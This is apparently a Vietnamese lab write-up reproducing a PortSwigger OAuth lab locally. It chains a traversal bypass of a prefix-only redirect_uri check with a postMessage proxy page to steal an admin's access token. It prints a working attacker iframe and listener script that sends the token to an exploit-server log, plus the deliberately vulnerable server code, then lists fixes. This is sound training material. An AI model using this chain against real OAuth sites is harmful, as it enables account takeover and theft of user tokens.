# Lab: Stealing OAuth access tokens via a proxy page (Bản tiếng Việt)

> **PortSwigger Web Security Academy — EXPERT** · tái hiện white-box (Python/aiohttp + Docker)
>
> **Mục tiêu:** chuỗi lỗ hổng bypass `redirect_uri` bằng đi xuyên thư mục (directory traversal) với `postMessage` lỗi trên iframe form bình luận của blog (một "trang trung gian" — proxy page) để đánh cắp access token của admin, gọi `/me`, và nộp API key của admin.
>
> **Tài khoản:** social `wiener:peter` · Nạn nhân dùng Chrome (bước postMessage diễn ra phía trình duyệt).

Bản tái hiện white-box: một process đóng vai **blog** (`blog.lvh.me:4500`), **mạng xã hội** (`social.lvh.me:4500`) và **exploit server** (`exploit.lvh.me:4500`), định tuyến theo Host header.

---

## 1. Tóm tắt (TL;DR) — chạy nhanh

```bash
docker compose up --build
```

| Trang | URL | Vai trò |
|---|---|---|
| Blog | http://blog.lvh.me:4500 | ứng dụng client; form bình luận được phục vụ dạng iframe (trang trung gian) |
| Mạng xã hội | http://social.lvh.me:4500 | nhà cung cấp OAuth (luồng implicit, kiểm tra redirect_uri chỉ theo tiền tố) |
| Exploit server | http://exploit.lvh.me:4500 | iframe + script lắng nghe, log truy cập tại `/log` |

```bash
python tests/verify_proxy_page.py   # toàn bộ chuỗi (Python thuần, không cần thư viện)
```

---

## 2. Thử thách

Hai lỗ hổng độc lập, được chuỗi lại:

1. **Danh sách trắng redirect_uri lỗi** (như lab trước) — chỉ kiểm tra tiền tố, không chuẩn hóa đường dẫn, nên `/oauth-callback/../post/comment/comment-form` vượt qua. Luồng implicit sau đó đặt access token vào **phân đoạn (fragment)** của trang form bình luận.
2. **Trang trung gian (proxy page)** — form bình luận là một trang iframe mà script của nó `postMessage` `window.location.href` — **bao gồm cả phân đoạn** — tới cửa sổ cha với `targetOrigin: '*'` (bất kỳ nguồn gốc nào). Bình thường cửa sổ cha là trang bài viết blog; không gì ngăn kẻ tấn công trở thành cửa sổ cha.

Chuỗi khai thác: kẻ tấn công nhúng một iframe của `/auth?...redirect_uri=<blog>/oauth-callback/../post/comment/comment-form&response_type=token`. Trình duyệt nạn nhân (đang có phiên mạng xã hội) tải iframe → token nằm trong phân đoạn của trang form bình luận *bên trong trang của kẻ tấn công* → `postMessage` trao toàn bộ URL (kèm token) cho script của kẻ tấn công → được ghi vào log.

---

## 3. Giải từng bước (bám sát solution chính thức)

1. Khảo sát luồng OAuth — luồng implicit; token đến tại `/oauth-callback#access_token=…`.
2. Xác nhận đi xuyên thư mục trên `redirect_uri` (tên miền ngoài bị chặn; `/../` được chấp nhận).
3. Audit blog: form bình luận là một trang iframe mà script postMessage `window.location.href` của nó tới `'*'`.
4. Trên exploit server, dựng iframe + script lắng nghe:

```html
<iframe src="http://social…/auth?client_id=…&redirect_uri=http://blog…/oauth-callback/../post/comment/comment-form&response_type=token&nonce=-1552239120&scope=openid%20profile%20email"></iframe>
<script>
    window.addEventListener('message', function(e) {
        fetch("/" + encodeURIComponent(e.data.data))
    }, false)
</script>
```

5. Xem thử exploit — log hiển thị toàn bộ URL của trang form bình luận **kèm phân đoạn chứa token**.
6. Gửi exploit tới nạn nhân; copy token của họ từ log (chú ý các ký tự URL-encode bao quanh!).
7. `GET /me` với `Authorization: Bearer STOLEN` → `apikey` của admin → nộp.

Transcript thô ([evidence/raw-proxy-page-transcript.txt](evidence/raw-proxy-page-transcript.txt)).

> ⚠ Bước postMessage diễn ra phía trình duyệt. Test local mô phỏng nó bằng HTTP thuần ("trình duyệt chạy script của form bình luận" = gửi href đầy đủ, kèm phân đoạn, tới exploit server — đúng như `fetch()` của script lắng nghe làm). Trỏ Chrome thật vào trang exploit để xem trực tiếp.

---

## 4. White-box: code lỗ hổng

**Danh sách trắng chỉ theo tiền tố, không chuẩn hóa** (`server.py` → `social_auth`):

```python
if not redirect_uri.startswith(BLOG_ORIGIN + "/"):
    return web.Response(status=400, text="redirect_uri not allowed")
# "/oauth-callback/../post/comment/comment-form" VƯỢT QUA: không chuẩn hóa đường dẫn
```

**Trang trung gian** (`server.py` → `comment_form`):

```html
<script>
    window.parent.postMessage({data: window.location.href}, '*');
</script>
```

Bất cứ gì nằm trong URL của trang này — kể cả phân đoạn token của luồng implicit — đều được phát sóng tới **mọi** nguồn gốc của cửa sổ cha.

Luồng dữ liệu:

```
nạn nhân → trang kẻ tấn công (/exploit)
   └─ iframe: /auth?redirect_uri=…/oauth-callback/../post/comment/comment-form&response_type=token
        → 302 blog /post/comment/comment-form#access_token=VICTIM-TOKEN
        → script form bình luận: postMessage({data: href(#token)}, '*')
   ← cửa sổ cha (kẻ tấn công) nhận được thông điệp
   └─ script lắng nghe: fetch('/' + encodeURIComponent(e.data.data)) → log truy cập
kẻ tấn công → GET /me (Bearer VICTIM-TOKEN) → apikey admin → nộp → giải quyết xong
```

Khai thác cần bốn điều kiện: bypass đi xuyên thư mục + token nằm trong phân đoạn URL + một trang phản chiếu phân đoạn vào `postMessage` tới `'*'` + cửa sổ cha do kẻ tấn công kiểm soát.

---

## 5. Cách khắc phục

| Tầng | Lỗ hổng | Khắc phục |
|---|---|---|
| redirect_uri | kiểm tra tiền tố, không chuẩn hóa | so khớp chính xác sau chuẩn hóa RFC 3986 |
| postMessage | `targetOrigin: '*'` | luôn truyền nguồn gốc tường minh (`https://blog…`) |
| Trang trung gian | phát sóng `location.href` (kèm phân đoạn) | không bao giờ gửi href đầy đủ; chỉ gửi các trường trong danh sách trắng |
| Luồng | token implicit nằm trong URL | luồng mã ủy quyền (authorization-code) + PKCE qua kênh backend |

---

## 6. Checklist học tập

- [ ] Giải thích vì sao phân đoạn token vô hình với server nhưng vẫn bị đánh cắp qua `postMessage`.
- [ ] Chuỗi bypass `redirect_uri` với trang trung gian form bình luận.
- [ ] Đánh cắp token của nạn nhân qua mục log của script lắng nghe.
- [ ] Dùng token với `/me` và nộp API key của admin.

---

*Tái hiện white-box cho bộ [PortSwigger Labs write-ups](../../../README.md). Nguồn: PortSwigger Web Security Academy — [Stealing OAuth access tokens via a proxy page](https://portswigger.net/web-security/oauth/lab-oauth-stealing-oauth-access-tokens-via-a-proxy-page).*